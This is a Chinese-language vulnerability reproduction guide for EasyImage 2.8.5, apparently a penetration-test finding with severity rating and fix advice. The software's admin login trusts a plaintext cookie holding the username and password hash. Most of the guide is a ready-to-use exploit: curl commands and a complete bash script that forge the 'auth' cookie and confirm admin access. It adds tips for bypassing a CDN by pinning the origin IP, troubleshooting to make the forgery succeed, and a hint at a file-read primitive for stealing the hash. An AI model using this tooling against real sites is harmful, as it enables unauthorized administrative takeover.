# EasyImage 2.8.5 管理员会话伪造（auth Cookie 明文承载密码哈希）

## 0. 结论与适用面
- 产品：EasyImage / EasyImages2.0（PHP 简单图床，单目录部署，后台 `/admin/index.php`）。
- 缺陷：登录态完全由客户端 Cookie `auth` 决定，其值为 `json_encode([$config['user'], $config['password']])` 的**明文 JSON 数组**（第 1 元素是管理员用户名，第 2 元素是口令 SHA256 哈希）。服务端 `_login()` 只做 `===` 严格相等比较，无签名、无 HMAC、无第二因子、不查会话表。
- 后果：**只要拿到用户名 + 密码哈希（无需明文口令）即可离线构造 Cookie 成为 level=1 管理员**；等价于「持有密码哈希即可当管理员」。
- 适用版本：已实测 EasyImage 2.8.5；同族未改 `_login()` 的版本应同样成立，需按第 2 步自证。

## 1. 前置条件
1. 目标后台 `/admin/index.php` 可达（EasyImage 默认无 IP 白名单/Basic Auth）。
2. 已知（或已取得）`config/config.php` 中的 `user` 与 `password`（password 为 SHA256 哈希）。获取途径按授权范围自选：
   - 任意文件读取原语（本例为同站 `app/hide.php?key=<key>`）；
   - 备份/配置泄露、目录遍历等。
   - **不需要**破解明文口令，也不需要登录成功后 Set-Cookie 的那份副本。
3. 网络：`curl --noproxy '*'` 直连；有 CDN 时用 `--resolve <host>:443:<origin_ip>` 钉源站（CDN 边缘会改写/注入 body，是体积判据失真的主要来源）。

## 2. 源码依据（判据根源，离线可查）
`apps/function.php`：
```php
function _login(){
    ...
    $browser_cookie = json_decode($_COOKIE['auth']);
    if ($browser_cookie[0] === $config['user'] && $browser_cookie[1] === $config['password'])
        return json_encode(array('code'=>200,'level'=>1,'messege'=>'尊敬的管理员'));
    ...
}
// 登录成功时：
setcookie('auth', json_encode(array($user, $password)), ...);   // Cookie 即"账号 + 密码哈希"明文
```
关键点：
- `json_decode` 后按数组下标取值 → 攻击者只需提交合法 JSON 数组 `["<user>","<sha256>"]`。
- 比较是 `===`（PHP 严格相等）→ 字符串必须**逐字节一致**（大小写敏感、不能带前后空格、不能是明文口令，除非 config 里存的本来就是明文）。
- 无签名/无过期时间校验/无服务端会话状态 → 伪造不受时间限制，可无限复用。

## 3. 复现步骤（改 `<host>` / `<origin_ip>` / `<user>` / `<hash>` 即用）

### 3.1 阴性基线（必做）
```bash
H=<host>; IP=<origin_ip>
curl -sS -k -4 --noproxy '*' --resolve $H:443:$IP \
     -o base.html -w 'base=%{http_code} %{size_download}\n' \
     https://$H/admin/index.php
```
判据：200 + 登录页（EasyImage 2.8.5 本例 14907B / md5 `6a511db2b36e53664f1cdaac75420998`），页面含 `name="user"`、`name="password"`、`../app/captcha.php`。

### 3.2 构造并提交伪造 Cookie
```bash
# Cookie 值 = URL 编码后的 ["<user>","<sha256>"]
PAYLOAD=$(python3 -c 'import json,sys,urllib.parse;print(urllib.parse.quote(json.JSONEncoder().encode([sys.argv[1],sys.argv[2]])))' "<user>" "<hash>")
# 等价手写：%5B%22<user>%22%2C%22<hash>%22%5D

curl -sS -k -4 --noproxy '*' --resolve $H:443:$IP \
     -b "auth=$PAYLOAD" \
     -o r2_index.html -w 'r2=%{http_code} %{size_download}\n' \
     https://$H/admin/index.php
```
命中判据（三条同时）：
- 200，体积明显大于登录页（本例 14907 → 15532）；
- 正文出现 `您好：<user>` 与 上传 / 历史 / 广场 / 统计 / 设置 / 退出 全菜单；
- 不再出现 `name="password"` 登录表单。

### 3.3 权限面落地（证明不是仅首页渲染）
```bash
# 管理员设置页
curl -sS -k -4 --noproxy '*' --resolve $H:443:$IP -b "auth=$PAYLOAD" \
     -o r3_setting.html -w 'setting=%{http_code} %{size_download}\n' \
     https://$H/admin/admin.inc.php
# 期望：200 / 约 123013B（2.8.5），title「图床设置 - img」，表单 name="user" value="<user>"

# 前台管理视图
curl -sS -k -4 --noproxy '*' --resolve $H:443:$IP -b "auth=$PAYLOAD" \
     -o r5_list.html -w 'list=%{http_code} %{size_download}\n' \
     https://$H/app/list.php
# 期望：200 / 约 22369B，含「您好：<user>」与「广场」
```

### 3.4 一次性脚本（可选）
```bash
#!/usr/bin/env bash
# usage: ./ei_cookie_forge.sh <host> <origin_ip> <user> <sha256>
set -u
H=$1; IP=$2; U=$3; HS=$4; B="https://$H"
C=$(python3 -c 'import json,sys,urllib.parse;print(urllib.parse.quote(json.JSONEncoder().encode([sys.argv[1],sys.argv[2]])))' "$U" "$HS")
for p in /admin/index.php /admin/admin.inc.php /app/list.php; do
  curl -sS -k -4 --noproxy '*' --resolve "$H:443:$IP" -b "auth=$C" \
       -o "/tmp/ei_$(echo "$p"|tr '/' '_').html" \
       -w "$p %{http_code} %{size_download}\n" "$B$p"
  sleep 2
done
grep -l "您好：$U" /tmp/ei_*.html && echo "[+] forged admin session OK"
```

## 4. 常见失败原因（按概率排序）
1. **Cookie 未做 URL 编码 / 编码错**：`,` `"` `[` `]` 在 `-b` 里会被 curl/中间层改写，必须整段百分号编码（或 `--cookie` 文件方式）。JSON 必须合法，`json_decode` 失败时 `$browser_cookie[0]` 为 null，直接判否。
2. **哈希形态不对**：config 里存的是 `SHA256(password)`（64 位小写 hex），不是明文口令；EasyImage 前端 `public/static/crypto/SHA256.js` 只是客户端预哈希，服务端比对的是 config 里的值。大小写、长度、是否带 salt 必须完全一致。
3. **走了代理/CDN 未钉源站**：平台 mitm 或 CDN 边缘会改写请求/注入 body，导致体积与 md5 判据全错 → `curl --noproxy '*'` + `--resolve` + `-k`。
4. **拿错 Cookie 名**：该套会话只认 `auth`；`/admin/filer.php`（文件管理器）用自有 `$_SESSION[RexHelper::$ssid]` + sha256 比对、`/app/viewlog.php` 走另一套校验，均不读 `auth`，用它们做判据会得到假阴性（本例分别回 10483B 登录表单 / 21B `Authentication error!`）。
5. **只打根路径**：`/admin/index.php` 命中后必须再打 `admin.inc.php`/`app/list.php` 证明管理面整体放行，否则可能只是缓存/静态壳。
6. **配置已轮换**：改了用户名或口令后旧哈希自动失效，需重新取 config。

## 5. 判级与边界
- 成立即 **critical**：未认证（仅凭从配置泄露得到的哈希）取得 level=1 管理员会话，可进上传/历史/广场/统计/设置/退出全菜单，可改图床设置。
- 本条目只主张「会话伪造 → 后台管理权限」。不要用它去凑服务器权限/数据库权限/兑换凭证等其它目标。
- 验证时保持只读：仅 GET，不 POST、不上传/删除/改名/改配置，避免破坏目标。

## 6. 修复建议
- `auth` Cookie 改为服务端会话 ID（随机不可预测、HttpOnly/Secure/SameSite），或对 `user+password` 做 HMAC 签名并加过期时间。
- 不要把口令哈希写入客户端 Cookie；口令哈希本身应视为敏感凭据（可作登录凭据）。
- 后台入口加 IP 白名单/Basic Auth；`app/hide.php` 之类的任意文件读取原语必须封堵（配置泄露是本条的入口前提）。